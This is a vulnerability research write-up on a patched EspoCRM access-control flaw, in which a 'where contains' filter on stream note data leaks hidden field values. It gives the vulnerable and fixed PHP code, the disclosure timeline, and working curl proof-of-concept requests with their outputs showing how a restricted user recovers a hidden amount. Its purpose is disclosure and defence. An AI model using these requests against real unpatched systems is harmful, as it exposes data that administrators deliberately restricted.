---
slug: espocrm-stream-where-hidden-field-values
title: Recovering hidden field values through the stream filter in EspoCRM
description: "EspoCRM up to 10.1.4 let a user search the stored audit data of stream notes, which revealed current and past values of fields their role hides."
og:
  title: Recovering hidden field values through the stream filter in EspoCRM
  description: How a where filter on the stream endpoint turned stored audit data into a yes-or-no oracle for fields hidden by field-level security. Fixed in EspoCRM 10.1.5, advisory GHSA-h9ff-3q26-2v3h (CVSS 3.1 4.3, medium).
coauthors:
  - simon
  - mattias
createdAt: 2026-12-17
updatedAt: 2026-12-17
publish: 2026-12-17
draft: false
tags:
  - Vulnerability Research
  - EspoCRM
  - Broken Access Control
  - Information Disclosure
  - Field-Level Security
  - PHP
  - Coordinated Disclosure
research:
  id: GHSA-h9ff-3q26-2v3h
  kind: advisory
  product: EspoCRM up to 10.1.4
  cvss: 4.3
  cvssVector: CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N
  status: patched
  disclosed: 2026-12-14
  advisory: https://github.com/espocrm/espocrm/security/advisories/GHSA-h9ff-3q26-2v3h
  # The article opens with its own facts table (score, CWEs, fixed version).
  card: false
related:
  - title: "Security research"
    href: "/notes/research"
    description: "Other disclosed findings, with severity and fix status."
  - title: "API security"
    href: "/notes/web/api-security"
    description: "Testing whether a server checks what each user may reach, including through filters and search."
  - title: "Account takeover in wallabag"
    href: "/notes/research/wallabag-tagging-rule-import-account-takeover"
    description: "Another oracle: a rule engine that answered questions about data the user could not read."
  - title: "Planted symlinks in rclone serve"
    href: "/notes/research/rclone-serve-links-symlink-read"
    description: "Another case where the output was protected and a second path to the same data was not."
---

# Recovering hidden field values through the stream filter in EspoCRM

By Drake Axelrod, Simon Nilsson and Mattias Döj.

## What we found

[EspoCRM](https://github.com/espocrm/espocrm) is an open source CRM. Roles can hide single fields from a user with field-level security: a sales assistant may read opportunities but not their amount. EspoCRM also keeps a stream for each record, a feed of notes that includes an entry for every change to an audited field, with the old and the new value.

The stream endpoint removed those values from the notes it returned to a user who may not read the field. It still let that user filter the stream with a `where` condition on the column where the values are stored. A `contains` condition on that column answers yes or no to "does the stored change contain this text", so the user could test guesses and recover the current value and every earlier value of the hidden field.

The maintainers fixed it in EspoCRM 10.1.5 and published [GHSA-h9ff-3q26-2v3h](https://github.com/espocrm/espocrm/security/advisories/GHSA-h9ff-3q26-2v3h).

| | |
| --- | --- |
| Product | EspoCRM |
| Affected | 10.1.4 and earlier (we tested 10.1.4) |
| Fixed | 10.1.5 |
| Advisory | [GHSA-h9ff-3q26-2v3h](https://github.com/espocrm/espocrm/security/advisories/GHSA-h9ff-3q26-2v3h) |
| Score | CVSS 3.1 4.3, medium, `AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N` |
| CVE | none assigned when this was written |
| CWE | CWE-200 (exposure of sensitive information), CWE-863 (incorrect authorization) |
| Needs | a login with stream access to the record, and a role that hides an audited field |

> **Note:** If you rely on field-level security in EspoCRM, upgrade to 10.1.5 or later. There is no setting that closes this on older versions.

## How the stream stores changes

When an audited field changes, `Tools/Stream/Service.php` writes a note of type Update. The note's `data` attribute holds the names of the changed fields and their values before and after (10.1.4, lines 927 to 932):

```php
$note->setData([
    Note::DATA_ATTR_FIELDS => $updatedFieldList,
    Note::DATA_ATTR_ATTRIBUTES => [
        'was' => (object) $was,
        'became' => (object) $became,
    ],
```

In the database that is one JSON text column, for example `{"fields":["amount"],"attributes":{"was":{"amount":50000,...},"became":{"amount":73000,...}}}`. The amount of an opportunity is audited by default.

An earlier advisory, [GHSA-mr36-xx82-qf6h](https://github.com/espocrm/espocrm/security/advisories/GHSA-mr36-xx82-qf6h) (CVE-2026-109959, fixed in 10.0.7), covered the output side: notes were returned with these values even when the reader's role hid the field. Since that fix, `Tools/Stream/NoteAccessControl.php` empties `fields`, `was` and `became` for fields the reader may not see.

## Root cause

The stream endpoints accept the same search parameters as list endpoints. `Tools/Stream/RecordService/QueryHelper.php` applies them to the query on the Note table (10.1.4, lines 72 to 85):

```php
if (
    $searchParams->getWhere() ||
    $searchParams->getTextFilter() ||
    $searchParams->getPrimaryFilter() ||
    $searchParams->getBoolFilterList() !== []
) {
    $builder = $this->selectBuilderFactory
        ->create()
        ->from(Note::ENTITY_TYPE)
        ->withComplexExpressionsForbidden()
        ->withWherePermissionCheck()
        ->withSearchParams(
```

`withWherePermissionCheck()` refuses conditions on attributes the user may not read. It checks the Note entity's own forbidden attributes. `data` is not one of them, because every user may read note data in general, and the field-level rules of the record the note belongs to are not consulted at this point. The values are removed later, from the result. The filter has already run on the stored text by then.

So the output was protected and the search was not. The number of matching notes, returned as `total`, tells the user whether a guess is right.

## Reading a hidden amount

The lab has a role, "Limited", that can read all opportunities and their streams, with the field `amount` set to read "no". The user `ua` has only that role. An administrator creates the opportunity "Stream Probe Deal" with amount 50000 and later changes it to 73000. Everything below is sent as `ua`.

<!-- steps -->

### Confirm the field is hidden

The record comes back without the amount, and filtering opportunities on the hidden field is refused:

```
$ curl -s -u ua:... "$B/Opportunity?where[0][type]=greaterThan&where[0][attribute]=amount&where[0][value]=1"
HTTP 400  Forbidden attribute 'amount' in where.
```

### Confirm the stream output is filtered

The stream shows the update note with its values removed, as the earlier fix intends:

```
$ curl -s -u ua:... "$B/Opportunity/$ID/stream"
Update note data: {"fields": [], "attributes": {"was": {}, "became": {}}}
```

### Ask the stored data instead

The same endpoint with a `contains` condition on `data`:

```
$ curl -s -u ua:... "$B/Opportunity/$ID/stream?where[0][type]=contains&where[0][attribute]=data&where[0][value]=\"amount\":73"
"amount":73     -> HTTP 200 total=1
"amount":74     -> HTTP 200 total=0
"amount":5      -> HTTP 200 total=1
"amount":6      -> HTTP 200 total=0
"amount":73000  -> HTTP 200 total=1
"amount":50000  -> HTTP 200 total=1
```

A total of 1 means a stored change contains the text. Extending the guess one character at a time recovers the value in about ten requests per digit. The guess `"amount":5` matches the old value, 50000, which the record itself no longer holds: the stream keeps the full history, so the user learns what the field used to be as well as what it is now.

<!-- /steps -->

`repro/poc.sh` runs these requests, and `repro/poc-output-10.1.4.txt` is its output on the lab.

## Preconditions and limits

- The attacker needs an account, and that account needs stream access to the record. A role that can read a record type usually has it.
- The field has to be audited, because only audited fields are written to the stream. Amounts, stages and statuses are audited by default, and an administrator can turn auditing on for any field.
- Only values that were changed while auditing was on are in the stream. A field that was set once when the record was created and never touched is not exposed this way.
- The answers are yes or no. Short values such as amounts, enums and dates take a handful of requests. Long free text takes proportionally more.
- We tested the record stream on 10.1.4. The global stream and user streams build their query with the same helper. We did not test them on 10.1.4.

The score is 4.3: any logged-in user with stream access, low confidentiality impact, nothing else. That fits a leak that is limited to audited fields and that an administrator chose to hide.

## The fix

EspoCRM 10.1.5 refuses the condition before the query is built. The commit [4f6cca4](https://github.com/espocrm/espocrm/commit/4f6cca4cc33d1c068ecf8414714ff2adabd435cd) adds a check to `QueryHelper::buildBaseQueryBuilder()`:

```php
private function checkWhere(?Item $where): void
{
    if (!$where) {
        return;
    }

    if ($this->scanner->hasAttribute($where, Note::FIELD_DATA)) {
        throw new Forbidden("Not allowed 'data' attribute in where.");
    }
}
```

`Scanner::hasAttribute()` walks nested `and`, `or` and `not` groups, so wrapping the condition does not get around it. The commit also adds tests for the stream service and the scanner.

We ran the same script on the official `espocrm/espocrm:10.1.5-apache` image. Every guess is now answered with 403 and the reason `Not allowed 'data' attribute in where.`, on the record stream and on the global stream. The two controls behave as before. The output is in `repro/poc-output-10.1.5.txt`.

The report suggested either adding `data` to the Note attributes a non-admin may not filter on, or building the stream filter from an allow-list. The fix is the first of those, applied in the stream query helper.

## Timeline

| Date | Event |
| --- | --- |
| 2026-11-24 | Reported to the maintainers through a GitHub private vulnerability report |
| 2026-11-24 | Report accepted the same day; fix committed ([4f6cca4](https://github.com/espocrm/espocrm/commit/4f6cca4cc33d1c068ecf8414714ff2adabd435cd)) |
| 2026-11-30 | EspoCRM 10.1.5 released with the fix |
| 2026-12-14 | [GHSA-h9ff-3q26-2v3h](https://github.com/espocrm/espocrm/security/advisories/GHSA-h9ff-3q26-2v3h) published |
| 2026-12-17 | This write-up published |

The maintainers accepted the report and committed a fix on the day it was sent, and released it six days later. The advisory credits the three of us as finders.

## References

- [GHSA-h9ff-3q26-2v3h](https://github.com/espocrm/espocrm/security/advisories/GHSA-h9ff-3q26-2v3h): vendor advisory
- [Fix commit 4f6cca4](https://github.com/espocrm/espocrm/commit/4f6cca4cc33d1c068ecf8414714ff2adabd435cd), "Check note where"
- [EspoCRM 10.1.5 release](https://github.com/espocrm/espocrm/releases/tag/10.1.5)
- [GHSA-mr36-xx82-qf6h](https://github.com/espocrm/espocrm/security/advisories/GHSA-mr36-xx82-qf6h): the earlier advisory that filtered the stream output
- [Report, script and lab](https://github.com/drakeaxelrod/security-research/tree/main/espocrm/GHSA-h9ff-3q26-2v3h-stream-where-hidden-field-values): a compose file that starts 10.1.4 and 10.1.5 side by side, and the output of each run
- [EspoCRM roles and field-level security](https://docs.espocrm.com/administration/roles-management/)
- [advisory.md](advisory.md): the report as sent to the maintainers <!-- public-only -->
- [repro/](repro): the lab and script <!-- public-only -->
